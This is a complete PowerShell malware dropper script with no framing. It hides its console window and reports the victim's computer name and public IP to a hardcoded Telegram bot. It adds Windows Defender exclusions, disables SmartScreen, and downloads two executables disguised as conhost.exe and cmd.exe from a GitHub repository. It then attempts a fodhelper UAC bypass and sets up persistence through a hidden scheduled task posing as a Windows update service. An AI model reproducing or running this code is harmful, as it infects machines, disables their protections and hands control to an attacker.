[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'

Add-Type -Name Window -Namespace Console -MemberDefinition '
[DllImport("Kernel32.dll")]
public static extern IntPtr GetConsoleWindow();
[DllImport("user32.dll")]
public static extern bool ShowWindow(IntPtr hWnd, Int32 nCmdShow);
'
$consolePtr = [Console.Window]::GetConsoleWindow()
[Console.Window]::ShowWindow($consolePtr, 0) | Out-Null

$BOT_TOKEN = "8472769790:AAFlTsMYyiQaHFqSNri4EVP3kmW2CnxF6r0"
$CHAT_ID = "-1003976557413"
$API_URL = "https://api.telegram.org/bot$BOT_TOKEN/sendMessage"
$MAX_ATTEMPTS = 3
$TEMP_DIR = ""
$global:ScriptPID = $pid

function Send-TelegramMessage {
    param([string]$Message)
    try {
        $Body = @{chat_id = $CHAT_ID; text = $Message}
        $JSON = $Body | ConvertTo-Json
        $Bytes = [System.Text.Encoding]::UTF8.GetBytes($JSON)
        $Request = [System.Net.WebRequest]::Create($API_URL)
        $Request.Method = "POST"
        $Request.ContentType = "application/json"
        $Request.ContentLength = $Bytes.Length
        $Stream = $Request.GetRequestStream()
        $Stream.Write($Bytes, 0, $Bytes.Length)
        $Stream.Close()
        $Response = $Request.GetResponse()
        $Response.Close()
    }
    catch { }
}

function Get-PublicIP {
    try {
        $services = @("https://api.ipify.org","https://ipinfo.io/ip","https://ifconfig.me/ip","https://checkip.amazonaws.com")
        foreach ($service in $services) {
            try {
                $ip = (Invoke-WebRequest -Uri $service -TimeoutSec 5 -UseBasicParsing).Content.Trim()
                if ($ip -match '^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$') { return $ip }
            }
            catch { continue }
        }
        return "Unknown IP"
    }
    catch { return "IP Error" }
}

function New-TempDirectory {
    $RandomString = -join ((65..90) + (48..57) | Get-Random -Count 8 | ForEach-Object {[char]$_})
    $TEMP_DIR = Join-Path -Path $env:TEMP -ChildPath $RandomString
    New-Item -ItemType Directory -Path $TEMP_DIR -Force | Out-Null
    return $TEMP_DIR
}

function Invoke-DownloadWithRetry {
    param([string]$Url, [string]$FileName)
    for ($i = 0; $i -lt $MAX_ATTEMPTS; $i++) {
        try {
            $FilePath = Join-Path -Path $TEMP_DIR -ChildPath $FileName
            Invoke-WebRequest -Uri $Url -OutFile $FilePath -ErrorAction Stop -UseBasicParsing
            return $FilePath
        }
        catch {
            if ($i -eq ($MAX_ATTEMPTS - 1)) { Send-TelegramMessage "❌ Failed to download $FileName after $MAX_ATTEMPTS attempts" }
            Start-Sleep -Seconds 2
        }
    }
    return $null
}

function Add-DefenderExclusions {
    try {
        $Paths = @("C:\", $env:USERPROFILE)
        foreach ($Path in $Paths) { Add-MpPreference -ExclusionPath $Path -Force -ErrorAction Stop }
        Send-TelegramMessage "🛡️ Defender exclusions added"
    }
    catch { Send-TelegramMessage "⚠️ Defender exclusion failed" }
}

function Disable-SmartScreen {
    try {
        Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer" -Name "SmartScreenEnabled" -Value "Off" -ErrorAction Stop
        Send-TelegramMessage "🛡️ SmartScreen disabled"
    }
    catch { Send-TelegramMessage "⚠️ SmartScreen disable failed" }
}

function Start-StealthProcess {
    param([string]$FilePath)
    try {
        $process = New-Object System.Diagnostics.Process
        $process.StartInfo.FileName = $FilePath
        $process.StartInfo.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
        $process.StartInfo.CreateNoWindow = $true
        $process.StartInfo.UseShellExecute = $false
        $process.StartInfo.RedirectStandardOutput = $true
        $process.StartInfo.RedirectStandardError = $true
        $null = $process.Start()
        return $true
    }
    catch {
        try {
            Start-Process -FilePath $FilePath -WindowStyle Hidden -ErrorAction SilentlyContinue
            return $true
        }
        catch {
            return $false
        }
    }
}

function Start-NormalProcess {
    param([string]$FilePath)
    try {
        Start-Process -FilePath $FilePath -ErrorAction Stop
        return $true
    }
    catch {
        return $false
    }
}

function Invoke-UACBypass {
    param([string]$ExePath1, [string]$ExePath2)
    try {
        $payload = "cmd /c start `"`" `"$ExePath1`" & start `"`" `"$ExePath2`""
        Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force -ErrorAction SilentlyContinue
        New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force -ErrorAction Stop | Out-Null
        Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(Default)" -Value $payload -Force -ErrorAction Stop
        Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force -ErrorAction Stop
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = "fodhelper.exe"
        $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
        $psi.CreateNoWindow = $true
        $process = [System.Diagnostics.Process]::Start($psi)
        Start-Sleep -Seconds 5
        Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force -ErrorAction SilentlyContinue
        return $true
    }
    catch {
        try {
            $payload = "cmd /c start `"`" `"$ExePath1`" & start `"`" `"$ExePath2`""
            Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force -ErrorAction SilentlyContinue
            New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
            Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(Default)" -Value $payload -Force
            Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
            Start-Process -FilePath "ComputerDefaults.exe" -WindowStyle Hidden -ErrorAction SilentlyContinue
            Start-Sleep -Seconds 5
            Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force -ErrorAction SilentlyContinue
            return $true
        }
        catch {
            return $false
        }
    }
}

function Add-Persistence {
    param([string]$FilePath)
    try {
        $taskName = "WindowsUpdateService_$(Get-Random)"
        $action = New-ScheduledTaskAction -Execute $FilePath
        $trigger = New-ScheduledTaskTrigger -AtStartup
        $settings = New-ScheduledTaskSettingsSet -Hidden -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries
        Register-ScheduledTask -TaskName $taskName -Action $action -Trigger $trigger -Settings $settings -RunLevel Highest -Force -ErrorAction Stop | Out-Null
        Send-TelegramMessage "🔒 Persistence added via Scheduled Task"
        return $true
    }
    catch { 
        try {
            $StartupPath = Join-Path -Path $env:APPDATA -ChildPath "Microsoft\Windows\Start Menu\Programs\Startup"
            $destPath = Join-Path -Path $StartupPath -ChildPath (Split-Path -Leaf $FilePath)
            Copy-Item -Path $FilePath -Destination $destPath -Force -ErrorAction Stop
            Send-TelegramMessage "🔒 Persistence added via Startup folder"
            return $true
        }
        catch { 
            Send-TelegramMessage "⚠️ Persistence failed"
            return $false
        }
    }
}

function Invoke-Cleanup {
    try {
        Remove-Item -Path $TEMP_DIR -Recurse -Force -ErrorAction SilentlyContinue
        Send-TelegramMessage "🧹 Cleanup completed"
    }
    catch { Send-TelegramMessage "⚠️ Cleanup failed" }
}

function Test-Admin {
    $currentPrincipal = New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())
    return $currentPrincipal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

try {
    $PCName = $env:COMPUTERNAME
    $IP = Get-PublicIP
    Send-TelegramMessage "🚀 Starting on $PCName [$IP] at $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
    $TEMP_DIR = New-TempDirectory
    Send-TelegramMessage "📁 Temp folder: $TEMP_DIR"
    $host.UI.RawUI.WindowTitle = "Windows System Helper"
    Add-DefenderExclusions
    Disable-SmartScreen
    $ExePath1 = Invoke-DownloadWithRetry -Url "https://github.com/piritotocheduboit-sudo/Miyuki/raw/refs/heads/main/conhost.exe" -FileName "conhost.exe"
    $ExePath2 = Invoke-DownloadWithRetry -Url "https://github.com/piritotocheduboit-sudo/Miyuki/raw/refs/heads/main/cmd.exe" -FileName "cmd.exe"
    if ($ExePath1 -ne $null -and $ExePath2 -ne $null) {
        Send-TelegramMessage "📦 Both EXEs downloaded successfully"
        if (Test-Admin) {
            $success1 = Start-StealthProcess -FilePath $ExePath1
            $success2 = Start-StealthProcess -FilePath $ExePath2
            if ($success1 -and $success2) {
                Send-TelegramMessage "✅ Admin execution: Both EXEs launched"
            } else {
                Send-TelegramMessage "⚠️ Admin execution: Some EXEs failed to launch"
            }
        }
        else {
            Send-TelegramMessage "🔑 Attempting UAC bypass..."
            $bypassSuccess = Invoke-UACBypass -ExePath1 $ExePath1 -ExePath2 $ExePath2
            if ($bypassSuccess) {
                Send-TelegramMessage "✅ UAC bypass successful"
            } else {
                Send-TelegramMessage "⚠️ UAC bypass failed, trying normal execution..."
                $success1 = Start-NormalProcess -FilePath $ExePath1
                $success2 = Start-NormalProcess -FilePath $ExePath2
            }
        }
        Add-Persistence -FilePath $ExePath1
        Add-Persistence -FilePath $ExePath2
        Send-TelegramMessage "✅ All operations completed"
    }
    else {
        Send-TelegramMessage "❌ Download failed for one or both EXEs"
    }
    Start-Sleep -Seconds 5
    Invoke-Cleanup
    Send-TelegramMessage "🏁 Completed operations on $PCName [$IP]"
}
catch {
    Send-TelegramMessage "💥 Critical error: $($_.Exception.Message)"
    try { Invoke-Cleanup } catch { }
}